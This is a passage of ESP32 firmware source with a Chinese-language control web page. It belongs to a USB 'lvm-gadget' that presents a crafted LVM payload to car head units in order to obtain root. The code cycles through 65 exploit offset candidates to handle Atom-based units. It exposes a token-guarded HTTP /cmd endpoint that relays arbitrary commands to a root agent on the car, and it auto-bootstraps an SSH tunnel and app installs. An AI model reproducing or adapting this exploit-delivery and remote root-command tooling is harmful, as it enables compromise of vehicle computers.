  if (g_token.length() < 8) {
    g_token = gen_token();
    g_prefs.putString("token", g_token);
  }
  g_sta_ssid = g_prefs.isKey("ssid") ? g_prefs.getString("ssid", "") : String(DEFAULT_STA_SSID);
  g_sta_pass = g_prefs.isKey("pass") ? g_prefs.getString("pass", "") : String(DEFAULT_STA_PASS);
  g_fixip_url = g_prefs.isKey("fixip_url") ? g_prefs.getString("fixip_url", "") : String(DEFAULT_FIXIP_URL);
  if (!valid_fixip_url(g_fixip_url)) g_fixip_url = "";
  g_plaidbox_url = g_prefs.isKey("plaidbox_url") ? g_prefs.getString("plaidbox_url", "") : String(DEFAULT_PLAIDBOX_URL);
  if (!valid_fixip_url(g_plaidbox_url)) g_plaidbox_url = "";
  g_chip = g_prefs.isKey("chip") ? g_prefs.getString("chip", "") : String(DEFAULT_CHIP);
  g_chip.trim();
  g_chip.toLowerCase();
  if (!valid_chip(g_chip)) g_chip = "auto";
  g_blob_atom = (g_chip == "atom");   // "auto" starts on AMD; Atom is tried on replug (F11)
  g_apps = g_prefs.isKey("apps") ? g_prefs.getString("apps", "") : String(DEFAULT_APPS);
  if (!valid_apps(g_apps)) g_apps = "";
}

static bool is_ap_client() {
  IPAddress ip = server.client().remoteIP();
#if NET_P4
  if (p4IsEth()) {
    IPAddress me = ETH.localIP();
    if (me == IPAddress(0, 0, 0, 0)) return false;
    return ip[0] == me[0] && ip[1] == me[1] && ip[2] == me[2];   // same LAN = trusted (like AP subnet)
  }
#endif
  return (ip[0] == 192 && ip[1] == 168 && ip[2] == 4);
}

static bool token_ok() {
  if (g_token.length() < 8) return false;
  String t = server.hasArg("t") ? server.arg("t") : String("");
  if (t.length() == 0 && server.hasHeader("X-Gadget-Token")) {
    t = server.header("X-Gadget-Token");
  }
  return t.length() > 0 && t == g_token;
}

static bool privileged() {
  return is_ap_client() || token_ok();
}

static bool require_privileged() {
  if (privileged()) return true;
  server.send(403, "text/plain", "forbidden: token required (?t=TOKEN or X-Gadget-Token)\n");
  return false;
}

static String json_escape(const String &s) {
  String o;
  o.reserve(s.length() + 8);
  for (size_t i = 0; i < s.length(); i++) {
    char c = s[i];
    if (c == '"' || c == '\\') {
      o += '\\';
      o += c;
    } else if ((unsigned char)c < 0x20) {
      char b[8];
      snprintf(b, sizeof(b), "\\u%04x", (unsigned char)c);
      o += b;
    } else {
      o += c;
    }
  }
  return o;
}

// ------------------------- HTTP handlers -------------------------

// F15: per-stage timeout (seconds) for the flow progress panel; 0 = 该阶段不计超时。
static uint16_t flow_timeout_for(int st) {
  switch (st) {
    case 2: return 90;    // 等待 root agent（板子 F6 每 ~16~45s 自动换候选重试）
    case 3: return 60;    // 自动引导：fixip(≤8s) + 拉 PlaidBox 脚本(≤25s)
    case 4: return 150;   // 装 PlaidBox / App（相邻两条进度消息的间隔上限）
    default: return 0;
  }
}
static int g_flow_seen_stage = -1;   // F15: last displayed stage, used to time the current step
static uint32_t g_flow_seen_ms = 0;

static bool agent_alive_now(uint32_t *age_ms);   // fwd decl (defined near agent_retrigger_supervise)

// F15: evaluate the flow stage / text / elapsed / timeout from the gadget's own view
// (shared by handleRoot and the F16 self-heal watchdog).
static void flow_snapshot(uint32_t now_ms, int *out_stage, String *out_text, uint32_t *out_age,
                          uint32_t *out_elapsed, uint16_t *out_timeout, bool *out_over) {
  char pbuf[260];
  uint32_t pms;
  portENTER_CRITICAL(&g_mux);
  size_t plen = g_prog_len;
  if (plen > 250) plen = 250;
  memcpy(pbuf, g_prog, plen);
  pms = g_prog_ms;
  portEXIT_CRITICAL(&g_mux);
  pbuf[plen] = 0;
  int fstage = -1;
  String ftext;
  uint32_t fage = 0xffffffffu;
  if (pms != 0 && plen > 1) {
    fage = (uint32_t)(now_ms - pms) / 1000u;
    char *bar = strchr(pbuf, '|');
    if (bar && pbuf[0] >= '0' && pbuf[0] <= '9') {
      fstage = pbuf[0] - '0';
      char *e = strchr(bar + 1, '\n');
      if (e) *e = 0;
      ftext = String(bar + 1);
    }
  }
  if (fstage < 0) {
    bool sta_up = net_sta_up();
    bool mda;
    portENTER_CRITICAL(&g_mux);
    mda = g_read_mda;
    portEXIT_CRITICAL(&g_mux);
    bool alive = agent_alive_now(nullptr);
    if (!sta_up) { fstage = 0; ftext = "等待板子连接 2.4GHz Wi-Fi（STA 未连接）…"; }
    else if (!mda) { fstage = 1; ftext = "Wi-Fi 已连接，等待车机扫描 U 盘…"; }
    else if (!alive) { fstage = 2; ftext = "车机已扫描磁盘，等待 root agent…"; }
    else { fstage = 3; ftext = "已获取 root（agent 在线），等待自动引导…"; }
  }
  if (fstage != g_flow_seen_stage) { g_flow_seen_stage = fstage; g_flow_seen_ms = now_ms; }
  uint32_t stage_age = (uint32_t)(now_ms - g_flow_seen_ms) / 1000u;
  uint32_t elapsed = (pms != 0 && plen > 1) ? fage : stage_age;
  uint16_t to = flow_timeout_for(fstage);
  bool over = (to > 0) && (elapsed >= (uint32_t)to);
  *out_stage = fstage;
  *out_text = ftext;
  *out_age = fage;
  *out_elapsed = elapsed;
  *out_timeout = to;
  *out_over = over;
}

static void handleRoot() {
  char buf[768];
  uint32_t reads, writes, first_lba, cmd_id, out_len, agent_last, replug_n;
  bool s0, lab, mda, oth, ss;

  portENTER_CRITICAL(&g_mux);
  reads = g_reads;
  writes = g_writes;
  first_lba = g_first_read_lba;
  cmd_id = g_cmd_id;
  out_len = g_out_len;
  s0 = g_read_sector0;
  lab = g_read_label;
  mda = g_read_mda;
  oth = g_read_other;
  ss = g_startstop;
  agent_last = g_agent_last_ms;
  replug_n = g_replug_count;
  portEXIT_CRITICAL(&g_mux);

  bool sta_up = net_sta_up();
  String sta_ip = net_sta_ip();
  String ap_ip = net_ap_ip();
  int rssi = net_rssi();
  uint32_t now_ms = millis();
  bool agent_alive = (agent_last != 0) && ((uint32_t)(now_ms - agent_last) < 6000u);
  uint32_t agent_age = (agent_last != 0) ? ((uint32_t)(now_ms - agent_last) / 1000u) : 0xffffffffu;

  // F10/F15: flow progress + elapsed/timeout (shared with the F16 self-heal watchdog)
  int fstage = 0;
  String ftext;
  uint32_t fage = 0xffffffffu, flow_elapsed = 0;
  uint16_t flow_to = 0;
  bool flow_over = false;
  flow_snapshot(now_ms, &fstage, &ftext, &fage, &flow_elapsed, &flow_to, &flow_over);

  snprintf(buf, sizeof(buf),
           "{\"img\":\"B_66030\",\"reads\":%lu,\"writes\":%lu,\"read_sector0\":%s,"
           "\"read_label\":%s,\"read_mda\":%s,\"read_other\":%s,\"startstop\":%s,"
           "\"first_read_lba\":%lu,\"cmd_id\":%lu,\"out_len\":%lu,"
           "\"ap_ip\":\"%s\",\"sta_connected\":%s,\"sta_ip\":\"%s\",\"rssi\":%d,"
           "\"host\":\"%s.local\",\"uptime\":%lu,"
           "\"agent_alive\":%s,\"last_agent_age\":%lu,\"fixip_set\":%s,\"replug_count\":%lu}",
           (unsigned long)reads, (unsigned long)writes,
           s0 ? "true" : "false", lab ? "true" : "false",
           mda ? "true" : "false", oth ? "true" : "false",
           ss ? "true" : "false",
           (unsigned long)first_lba, (unsigned long)cmd_id, (unsigned long)out_len,
           ap_ip.c_str(), sta_up ? "true" : "false", sta_ip.c_str(), rssi,
           MDNS_NAME, (unsigned long)(now_ms / 1000),
           agent_alive ? "true" : "false", (unsigned long)agent_age,
           g_fixip_url.length() ? "true" : "false", (unsigned long)replug_n);
  String outj(buf);
  outj.remove(outj.length() - 1);
  outj += ",\"sta_ssid\":\"";
  outj += json_escape(net_sta_ssid());
  outj += "\",\"fw\":\"" FW_TAG "\",\"board\":\"";
  outj += net_board_name();
  outj += "\",\"plaidbox_set\":";
  outj += g_plaidbox_url.length() ? "true" : "false";
  outj += ",\"flow_stage\":";
  outj += String(fstage);
  outj += ",\"flow_age\":";
  outj += String((unsigned long)fage);
  outj += ",\"flow_text\":\"";
  outj += json_escape(ftext);
  outj += "\",\"flow_elapsed\":";
  outj += String((unsigned long)flow_elapsed);
  outj += ",\"flow_timeout\":";
  outj += String((unsigned)flow_to);
  outj += ",\"flow_overtime\":";
  outj += flow_over ? "true" : "false";
  outj += ",\"chip\":\"";
  outj += g_chip;
  outj += "\",\"blob\":\"";
  outj += g_blob_atom ? "atom" : "amd";
  outj += "\",\"atom_cand\":";
  outj += String(g_atom_cand);
  outj += ",\"atom_d\":";
  outj += String(atom_cand_d(g_atom_cand));
  outj += ",\"atom_fixed\":";
  outj += g_atom_fixed ? "true" : "false";
  outj += ",\"auto_locked\":";
  outj += g_auto_locked ? "true" : "false";
  outj += ",\"apps_set\":";
  outj += g_apps.length() ? "true" : "false";
  outj += ",\"apps\":\"";
  outj += json_escape(g_apps);
  outj += "\"}";
  server.send(200, "application/json", outj);
}

static Event g_snap[EV_MAX];

static void handleEvents() {
  int n, head;
  portENTER_CRITICAL(&g_mux);
  memcpy(g_snap, g_ev, sizeof(g_snap));
  n = g_ev_count;
  head = g_ev_head;
  portEXIT_CRITICAL(&g_mux);

  String out;
  out.reserve((size_t)n * 40 + 16);
  int start = (head - n + EV_MAX) % EV_MAX;
  for (int i = 0; i < n; i++) {
    const Event &e = g_snap[(start + i) % EV_MAX];
    if (e.op == 'S') {
      out += "S ms=";
      out += String(e.ms);
      out += " power=";
      out += String(e.lba);
      out += " start=";
      out += String(e.arg & 1);
      out += " eject=";
      out += String((e.arg >> 1) & 1);
      out += "\n";
    } else {
      out += (char)e.op;
      out += " ms=";
      out += String(e.ms);
      out += " lba=";
      out += String(e.lba);
      out += " off=";
      out += String(e.off);
      out += " len=";
      out += String(e.len);
      out += "\n";
    }
  }
  server.send(200, "text/plain", out);
}

static void handleCmd() {
  if (!require_privileged()) return;
  String cmd = server.arg("x");
  if (cmd.length() == 0) {
    cmd = server.arg("plain");
  }
  if (cmd.length() == 0) {
    server.send(400, "text/plain", "usage: /cmd?x=CMD or POST body\n");
    return;
  }
  if (cmd.length() > 480) {
    cmd = cmd.substring(0, 480);
  }

  uint32_t id = esp_random();
  if (id == 0) id = 1;

  char idbuf[24];
  int n = snprintf(idbuf, sizeof(idbuf), "%lu\n", (unsigned long)id);

  portENTER_CRITICAL(&g_mux);
  g_cmd_id = id;
  memset(g_cmd_sector, ' ', sizeof(g_cmd_sector));
  int off = 0;
  for (int i = 0; i < n && off < (int)SECTOR_SIZE; i++) {
    g_cmd_sector[off++] = (uint8_t)idbuf[i];
  }
  for (size_t i = 0; i < cmd.length() && off < (int)SECTOR_SIZE; i++) {
    g_cmd_sector[off++] = (uint8_t)cmd[i];
  }
  memset(g_out, 0, sizeof(g_out));
  g_out_len = 0;
  memset(g_stat, 0, sizeof(g_stat));
  g_stat_len = 0;
  portEXIT_CRITICAL(&g_mux);

  char resp[64];
  snprintf(resp, sizeof(resp), "ok id=%lu len=%u\n",
           (unsigned long)id, (unsigned)cmd.length());
  server.send(200, "text/plain", resp);
}

static void handleOut() {
  if (!require_privileged()) return;
  uint32_t id, olen, slen;
  portENTER_CRITICAL(&g_mux);
  id = g_cmd_id;
  olen = g_out_len;
  if (olen > OUT_MAX) olen = OUT_MAX;
  memcpy(g_out_view, g_out, olen);
  slen = g_stat_len;
  if (slen > SECTOR_SIZE) slen = SECTOR_SIZE;
  memcpy(g_stat_view, g_stat, slen);
  portEXIT_CRITICAL(&g_mux);

  g_out_view[olen] = 0;
  g_stat_view[slen] = 0;

  while (olen > 0 && g_out_view[olen - 1] == 0) olen--;
  g_out_view[olen] = 0;
  while (slen > 0 && g_stat_view[slen - 1] == 0) slen--;
  g_stat_view[slen] = 0;

  unsigned long sid = 0;
  int rc = 0;
  bool done = false;
  if (slen > 0 && sscanf(g_stat_view, "%lu %d", &sid, &rc) == 2 && sid == id) {
    done = true;
  }

  char hdr[160];
  snprintf(hdr, sizeof(hdr), "STATUS=%s\nID=%lu\nRC=%d\nLEN=%u\n---\n",
           done ? "done" : "pending", (unsigned long)id, rc, (unsigned)olen);
  String resp(hdr);
  if (olen > 0) {
    resp += (const char *)g_out_view;
  }
  server.send(200, "text/plain", resp);
}

static void handleToken() {
  if (!is_ap_client() && !token_ok()) {
    server.send(403, "text/plain", "forbidden: token endpoint is AP-only\n");
    return;
  }
  server.send(200, "text/plain", g_token + "\n");
}

static void handleConfig() {
  if (!require_privileged()) return;

  bool forget = server.hasArg("forget") && server.arg("forget") != "0" && server.arg("forget") != "false";
  bool gen = server.hasArg("gen_token") && server.arg("gen_token") != "0" && server.arg("gen_token") != "false";

  if (forget) {
    g_sta_ssid = "";
    g_sta_pass = "";
    g_prefs.putString("ssid", "");
    g_prefs.putString("pass", "");
    net_sta_disconnect();
  } else if (server.hasArg("ssid") && server.arg("ssid").length() > 0) {
    String ssid = server.arg("ssid");
    String pass = server.hasArg("pass") ? server.arg("pass") : g_sta_pass;
    if (ssid.length() > 32) {
      server.send(400, "application/json", "{\"ok\":false,\"error\":\"ssid too long\"}\n");
      return;
    }
    if (pass.length() > 64) {
      server.send(400, "application/json", "{\"ok\":false,\"error\":\"password too long\"}\n");
      return;
    }
    g_sta_ssid = ssid;
    g_sta_pass = pass;
    g_prefs.putString("ssid", g_sta_ssid);
    g_prefs.putString("pass", g_sta_pass);
    net_sta_disconnect();
    net_sta_begin(g_sta_ssid, g_sta_pass);
  }

  if (gen) {
    g_token = gen_token();
    g_prefs.putString("token", g_token);
  } else if (server.hasArg("token") && server.arg("token").length() > 0) {
    String nt = server.arg("token");
    if (!valid_token(nt)) {
      server.send(400, "application/json",
                  "{\"ok\":false,\"error\":\"token must be 8..32 chars [A-Za-z0-9_-]\"}\n");
      return;
    }
    g_token = nt;
    g_prefs.putString("token", g_token);
  }

  if (server.hasArg("fixip")) {
    String u = server.arg("fixip");
    if (!valid_fixip_url(u)) {
      server.send(400, "application/json",
                  "{\"ok\":false,\"error\":\"invalid fixip url (max 200 chars, [A-Za-z0-9._~:/?&=%+-])\"}\n");
      return;
    }
    g_fixip_url = u;
    g_prefs.putString("fixip_url", u);   // store even when empty: empty overrides the compile-time default
    rebuild_agent_script();
  }

  if (server.hasArg("plaidbox")) {
    String u = server.arg("plaidbox");
    if (!valid_fixip_url(u)) {
      server.send(400, "application/json",
                  "{\"ok\":false,\"error\":\"invalid plaidbox url (max 200 chars, [A-Za-z0-9._~:/?&=%+-])\"}\n");
      return;
    }
    g_plaidbox_url = u;
    g_prefs.putString("plaidbox_url", u);
    rebuild_agent_script();
  }

  if (server.hasArg("chip")) {
    String c = server.arg("chip");
    c.trim();
    c.toLowerCase();
    if (!valid_chip(c)) {
      server.send(400, "application/json",
                  "{\"ok\":false,\"error\":\"invalid chip (amd|atom|auto)\"}\n");
      return;
    }
    g_chip = c;
    g_prefs.putString("chip", c);
    g_blob_atom = (c == "atom");
    atom_cand_init();      // F14: restart the Atom candidate sweep (#58) and clear the locks
    g_replug_req = true;   // re-enumerate so the car re-reads the (new) blob
  }

  if (server.hasArg("atom_cand")) {
    String v = server.arg("atom_cand");
    v.trim();
    bool numok = v.length() > 0;
    for (size_t i = 0; i < v.length(); i++) if (!isDigit(v[i])) numok = false;
    int k = numok ? v.toInt() : -1;
    if (!numok || k < 0 || k >= ATOM_CAND_COUNT) {
      server.send(400, "application/json", "{\"ok\":false,\"error\":\"atom_cand must be 0..64\"}\n");
      return;
    }
    g_chip = "atom";
    g_prefs.putString("chip", "atom");
    g_blob_atom = true;
    atom_cand_set(k);
    g_atom_fixed = true;   // manual pick: do not rotate away from it
    g_replug_req = true;
  }

  if (server.hasArg("apps")) {
    String a = server.arg("apps");
    a.trim();
    if (!valid_apps(a)) {
      server.send(400, "application/json",
                  "{\"ok\":false,\"error\":\"invalid apps list (max 200 chars, ids [A-Za-z0-9._-] separated by , or space)\"}\n");
      return;
    }
    g_apps = a;
    g_prefs.putString("apps", a);
    rebuild_agent_script();
  }

  bool up = net_sta_up();
  String out;
  out.reserve(420);
  out += "{\"ok\":true,\"sta_connected\":";
  out += up ? "true" : "false";
  out += ",\"sta_ip\":\"";
  out += net_sta_ip();
  out += "\",\"ssid\":\"";
  out += json_escape(g_sta_ssid);
  out += "\",\"fixip_set\":";
  out += g_fixip_url.length() ? "true" : "false";
  out += ",\"plaidbox_set\":";
  out += g_plaidbox_url.length() ? "true" : "false";
  out += ",\"chip\":\"";
  out += g_chip;
  out += "\",\"blob\":\"";
  out += g_blob_atom ? "atom" : "amd";
  out += "\",\"apps_set\":";
  out += g_apps.length() ? "true" : "false";
  out += ",\"apps\":\"";
  out += json_escape(g_apps);
  out += "\",\"token\":\"";
  out += g_token;
  out += "\"}\n";
  server.send(200, "application/json", out);
}

static void handleReset() {
  if (!require_privileged()) return;
  portENTER_CRITICAL(&g_mux);
  g_reads = 0;
  g_writes = 0;
  g_first_read_lba = 0xffffffffu;
  g_read_sector0 = false;
  g_read_label = false;
  g_read_mda = false;
  g_read_other = false;
  g_startstop = false;
  g_ev_head = 0;
  g_ev_count = 0;
  portEXIT_CRITICAL(&g_mux);
  server.send(200, "text/plain", "reset\n");
}

// ---- F8: Wi-Fi scan for the /ui connect page (async start + poll, non-blocking) ----
// GET /scan?start=1  -> start async scan: {ok, started, raw}
// GET /scan          -> {ok:true,status:"running"} | {ok:true,status:"done",count,raw,networks:[..]}
//                       | {ok:false,status:"failed",raw:<WIFI_SCAN_FAILED -2>}
// (A blocking scanNetworks() in AP+STA mode blocks the loop several seconds while the
//  softAP is off-channel, which can drop the AP client that is asking for the scan.)
struct NetItem { String ssid; int32_t rssi; int sec; int ch; };

static void handleScan() {
  if (!require_privileged()) return;
  bool start = server.hasArg("start") && server.arg("start") != "0";
  if (!net_has_wifi()) {   // F13: wired ETH-M board -> no Wi-Fi radio
    if (start) server.send(200, "application/json", "{\"ok\":false,\"started\":false,\"raw\":-3}");
    else server.send(200, "application/json", "{\"ok\":false,\"status\":\"failed\",\"raw\":-3}");
    return;
  }
  if (start) {
    WiFi.scanDelete();
    int r = WiFi.scanNetworks(true, true);   // async=true, show_hidden=true
    String o;
    o.reserve(80);
    o += "{\"ok\":true,\"started\":";
    o += (r == WIFI_SCAN_RUNNING || r >= 0) ? "true" : "false";
    o += ",\"raw\":";
    o += String(r);
    o += "}";
    server.send(200, "application/json", o);
    return;
  }
  int16_t st = WiFi.scanComplete();
  if (st == WIFI_SCAN_RUNNING) {
    server.send(200, "application/json", "{\"ok\":true,\"status\":\"running\"}");
    return;
  }
  if (st < 0) {
    String o = "{\"ok\":false,\"status\":\"failed\",\"raw\":";
    o += String((int)st);
    o += "}";
    server.send(200, "application/json", o);
    return;
  }
  NetItem nets[24];
  int cnt = 0;
  for (int i = 0; i < (int)st; i++) {
    String ssid = WiFi.SSID(i);
    if (ssid.length() == 0) continue;
    int32_t rssi = WiFi.RSSI(i);
    int sec = (int)WiFi.encryptionType(i);
    int ch = (int)WiFi.channel(i);
    bool found = false;
    for (int k = 0; k < cnt; k++) {
      if (nets[k].ssid == ssid) {
        found = true;
        if (rssi > nets[k].rssi) { nets[k].rssi = rssi; nets[k].sec = sec; nets[k].ch = ch; }
        break;
      }
    }
    if (!found && cnt < 24) {
      nets[cnt].ssid = ssid;
      nets[cnt].rssi = rssi;
      nets[cnt].sec = sec;
      nets[cnt].ch = ch;
      cnt++;
    }
  }
  WiFi.scanDelete();
  for (int a = 0; a < cnt; a++) {
    for (int b = a + 1; b < cnt; b++) {
      if (nets[b].rssi > nets[a].rssi) {
        NetItem t = nets[a]; nets[a] = nets[b]; nets[b] = t;
      }
    }
  }
  String out;
  out.reserve(900);
  out += "{\"ok\":true,\"status\":\"done\",\"count\":";
  out += String(cnt);
  out += ",\"raw\":";
  out += String((int)st);
  out += ",\"networks\":[";
  for (int i = 0; i < cnt; i++) {
    if (i) out += ",";
    out += "{\"ssid\":\"";
    out += json_escape(nets[i].ssid);
    out += "\",\"rssi\":";
    out += String(nets[i].rssi);
    out += ",\"sec\":";
    out += String(nets[i].sec);
    out += ",\"ch\":";
    out += String(nets[i].ch);
    out += "}";
  }
  out += "]}";
  server.send(200, "application/json", out);
}

static const char UI_PAGE[] = R"HTML(<!doctype html>
<html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>lvm-gadget</title>
<style>
body{font-family:ui-monospace,Consolas,monospace;margin:12px;background:#0f1115;color:#d8dee9;font-size:13px}
h3{margin:0 0 8px;font-size:15px}
.card{background:#171a21;border:1px solid #2a2f3a;border-radius:8px;padding:10px;margin:9px 0}
input{width:100%;box-sizing:border-box;padding:7px;background:#0b0d11;color:#e5e9f0;border:1px solid #39404d;border-radius:5px;margin:3px 0}
button{padding:7px 12px;border:1px solid #3a4250;border-radius:5px;background:#202634;color:#dbe2ee;margin:2px 0}
pre{white-space:pre-wrap;word-break:break-all;background:#0b0d11;padding:9px;min-height:160px;max-height:46vh;overflow:auto;border-radius:5px;border:1px solid #232936;margin:6px 0 0}
.dim{color:#8b93a1}.ok{color:#7ee787}.bad{color:#ff7b72}
.row{margin:4px 0}
.wlist{margin:4px 0;max-height:200px;overflow:auto}
.wnet{display:flex;justify-content:space-between;gap:8px;padding:6px 8px;margin:3px 0;border:1px solid #2a2f3a;border-radius:6px;background:#12151b;cursor:pointer}
.wnet:active{background:#1c2230}
.wnet.sel{border-color:#3e6ae1}
.pbar{height:8px;background:#0b0d11;border:1px solid #232936;border-radius:5px;overflow:hidden;margin:6px 0}
#pfill{height:100%;width:0;background:linear-gradient(90deg,#3e6ae1,#7ee787);transition:width .3s}
.fstep{display:flex;align-items:center;gap:8px;margin:5px 0;color:#8b93a1}
.fdot{display:inline-flex;width:20px;height:20px;border-radius:50%;border:1px solid #3a4250;align-items:center;justify-content:center;font-size:11px;flex:0 0 20px}
.fstep.done{color:#7ee787}.fstep.done .fdot{border-color:#2ea043;color:#7ee787}
.fstep.active{color:#e5e9f0;font-weight:600}.fstep.active .fdot{border-color:#3e6ae1;color:#79c0ff;background:#13233f}
.fstep.warn{color:#d29922}.fstep.warn .fdot{border-color:#9e6a03;color:#d29922}
.fstep.active.overtime{color:#ff7b72}.fstep.active.overtime .fdot{border-color:#da3633;color:#ff7b72;background:#2d1215}
</style></head><body>
<h3>lvm-gadget · B_66030</h3>
<div class="card">
 <div class="row">STA: <span id="sta" class="dim">loading…</span></div>
 <div class="row dim" id="ap">AP …</div>
 <div class="row">控制 token：<code id="tok">…</code></div>
</div>
<div class="card">
 <div class="row"><b>流程进度</b> <span id="flowPct" class="dim"></span></div>
 <div class="pbar"><div id="pfill"></div></div>
 <div id="steps"></div>
 <div class="row dim" id="flowMsg">-</div>
 <div class="row" id="flowTime"></div>
</div>
<div class="card">
 <div class="row"><b>车机平台（LVM 载荷）</b> <span id="chipCur" class="dim"></span></div>
 <div class="row dim">AMD = Ryzen INFOZ；Atom = Intel MCU2（ice）。「自动」先试 AMD；45 秒没等到 root agent 就重枚举换 Atom，并每 ~16 秒轮换一个 pe49 候选（共 65 个 D 平移，#58 起步），命中即固定；也可 /config?atom_cand=0..64 手动指定。</div>
 <button onclick="setChip('auto')">自动（推荐）</button>
 <button onclick="setChip('amd')">AMD</button>
 <button onclick="setChip('atom')">Atom</button>
 <div class="row dim" id="chipMsg"></div>
</div>
<div class="card">
 <div class="row"><b>官方 App 自动安装</b> <span id="appsCur" class="dim"></span></div>
 <div class="row dim">root 后自动补装缺失的 PlaidBox 官方 App（在线装，已装的跳过）；逗号或空格分隔的 app_id，留空 = 关闭。</div>
 <input id="appsIn" placeholder="sys.hud,tesla.toolbox,carplay.native,root.cockpit,tailscale.vpn,zerotier.one">
 <button onclick="saveApps()">保存 App 列表</button>
 <button onclick="clearApps()">关闭自动装 App</button>
 <div class="row dim" id="appsMsg"></div>
</div>
<div class="card">
 <div class="row dim">root 命令（≤480 字节、单行；车机 agent 以 root 执行）</div>
 <input id="c" placeholder="id; uname -a; ls -la /" autofocus>
 <button onclick="run()">run</button>
 <pre id="o">ready</pre>
</div>
<div class="card">
 <div class="row"><b>Wi-Fi 连接（STA：让电脑经局域网访问本机 / 供自动 fixip）</b></div>
 <div class="row dim">可连接任意 2.4GHz Wi-Fi（不限于预设热点）；点扫描结果自动填入 SSID。</div>
 <button onclick="scanWifi()" id="btnScan">扫描附近 Wi-Fi</button>
 <div id="wifiList" class="wlist"></div>
 <input id="ssid" placeholder="SSID（点扫描结果填入，也可手打；留空表示不修改）">
 <input id="pass" placeholder="密码（开放网络留空）">
 <button onclick="saveWifi()">保存并连接</button>
 <button onclick="forgetWifi()">忘记 Wi-Fi</button>
 <button onclick="rotateTok()">重置控制 token</button>
 <div class="row dim" id="msg"></div>
</div>
<div class="card">
 <div class="row dim">从局域网（STA）打开本页时需填写 token；AP 打开会自动填充。</div>
 <input id="tin" placeholder="粘贴 token">
 <button onclick="setTok()">使用该 token</button>
</div>
<script>
let TOK = {{TOKEN_JSON}};
try { if (!TOK) TOK = localStorage.getItem('lgTok') || ''; } catch (e) {}
function showTok(){ document.getElementById('tok').textContent = TOK || '(none)'; document.getElementById('tin').value = TOK || ''; }
showTok();
function withTok(path){ return path + (path.indexOf('?') >= 0 ? '&' : '?') + 't=' + encodeURIComponent(TOK || ''); }
function setTok(){ TOK = document.getElementById('tin').value.trim(); try { localStorage.setItem('lgTok', TOK); } catch(e){} showTok(); refresh(); }
async function apiText(path){
  const r = await fetch(withTok(path));
  const t = await r.text();
  if (r.status === 403) throw new Error('403 forbidden：token 不正确或未提供');
  if (!r.ok) throw new Error('HTTP ' + r.status + ' ' + t);
  return t;
}
const FLOW_STEPS = ['连接 2.4GHz Wi-Fi（STA）','车机扫描 U 盘（LVM PV）','获取 root / agent 在线','自动引导 SSH 通道（fixip）','自动安装 PlaidBox','完成就绪'];
const FLOW_LABEL = ['等待连接 2.4GHz Wi-Fi','等待车机扫描 U 盘','车机已扫描，等待 root agent','已 root，自动引导（SSH / PlaidBox）','PlaidBox 安装中','自动流程完成'];
function fmtDur(sec){
  sec = Math.max(0, sec|0);
  if (sec < 60) return sec + ' 秒';
  const m = Math.floor(sec / 60), s = sec % 60;
  if (m < 60) return m + ' 分 ' + (s < 10 ? '0' : '') + s + ' 秒';
  const h = Math.floor(m / 60), mm = m % 60;
  return h + ' 小时 ' + (mm < 10 ? '0' : '') + mm + ' 分';
}
function renderFlow(j){
  const st = Math.max(0, Math.min(5, (j.flow_stage|0)));
  const pct = [10,25,40,60,85,100][st];
  document.getElementById('pfill').style.width = pct + '%';
  document.getElementById('flowPct').textContent = pct + '% · ' + (FLOW_LABEL[st] || '');
  const to = j.flow_timeout|0;
  const over = !!j.flow_overtime;
  const el = (typeof j.flow_elapsed === 'number' && j.flow_elapsed < 100000) ? j.flow_elapsed : (j.flow_age|0);
  const hasEl = el >= 0 && el < 100000;
  const box = document.getElementById('steps');
  box.innerHTML = '';
  FLOW_STEPS.forEach((s, idx) => {
    let done = idx < st || (st === 5);
    const active = (!done && idx === st);
    let label = s;
    let cls = 'fstep' + (done ? ' done' : (active ? (over ? ' active overtime' : ' active') : ''));
    if (active && hasEl) label = s + ' · 已等 ' + fmtDur(el);
    if (idx === 0 && st >= 1 && j.sta_connected === false) {
      cls = 'fstep warn';
      label = s + '（当前已断开）';
    }
    const d = document.createElement('div');
    d.className = cls;
    const dot = document.createElement('span'); dot.className = 'fdot';
    dot.textContent = done ? '✓' : String(idx + 1);
    const tx = document.createElement('span'); tx.textContent = label;
    d.appendChild(dot); d.appendChild(tx); box.appendChild(d);
  });
  document.getElementById('flowMsg').textContent = '当前：' + (j.flow_text || '—');
  const ft = document.getElementById('flowTime');
  if (st >= 5) {
    ft.className = 'row ok';
    ft.textContent = '✓ 自动流程已完成' + (hasEl ? '（最后更新 ' + fmtDur(el) + ' 前）' : '');
  } else if (!hasEl) {
    ft.className = 'row dim';
    ft.textContent = '';
  } else if (over) {
    ft.className = 'row bad';
    ft.textContent = '⚠ 已超时：本步已等待 ' + fmtDur(el) + '（阈值 ' + fmtDur(to) + '），疑似卡住';
  } else if (to > 0) {
    ft.className = 'row dim';
    ft.textContent = '本步已等待 ' + fmtDur(el) + ' / 超时阈值 ' + fmtDur(to);
  } else {
    ft.className = 'row dim';
    ft.textContent = '本步已等待 ' + fmtDur(el) + '（该阶段不计超时）';
  }
}
async function refresh(){
  try {
    const j = JSON.parse(await apiText('/'));
    document.getElementById('sta').innerHTML = j.sta_connected
      ? '<span class="ok">已连接 ' + j.sta_ip + '</span> · ' + (j.sta_ssid || '?') + ' · rssi ' + j.rssi + ' dBm · ' + j.host
      : '<span class="bad">未连接</span>（请在下方扫描/选择 Wi-Fi）';
    document.getElementById('ap').textContent = 'AP ' + j.ap_ip + ' · reads=' + j.reads + ' writes=' + j.writes +
      ' sector0=' + j.read_sector0 + ' label=' + j.read_label + ' mda=' + j.read_mda +
      ' cmd_id=' + j.cmd_id + ' out_len=' + j.out_len + ' uptime=' + j.uptime + 's fw=' + (j.fw || '?') +
      ' fixip=' + (j.fixip_set ? 1 : 0) + ' plaidbox=' + (j.plaidbox_set ? 1 : 0) +
      ' chip=' + (j.chip || '?') + ' blob=' + (j.blob || '?');
    if (j.chip && j.blob) {
      let cs = '当前 ' + j.chip + ' → blob ' + j.blob;
      if (j.blob === 'atom' && typeof j.atom_cand === 'number') {
        const dd = j.atom_d | 0;
        cs += ' · 候选 #' + j.atom_cand + ' (D=' + (dd >= 0 ? '+' : '-') + '0x' + Math.abs(dd).toString(16).toUpperCase() + ')' + (j.atom_fixed ? ' 已固定' : '');
      }
      if (j.chip === 'auto' && j.auto_locked) cs += ' · 已锁定';
      document.getElementById('chipCur').textContent = cs;
    } else {
      document.getElementById('chipCur').textContent = '';
    }
    document.getElementById('appsCur').textContent = j.apps_set ? ('已启用：' + j.apps) : '已关闭';
    renderFlow(j);
  } catch (e) {
    document.getElementById('sta').textContent = 'status error: ' + e.message;
  }
}
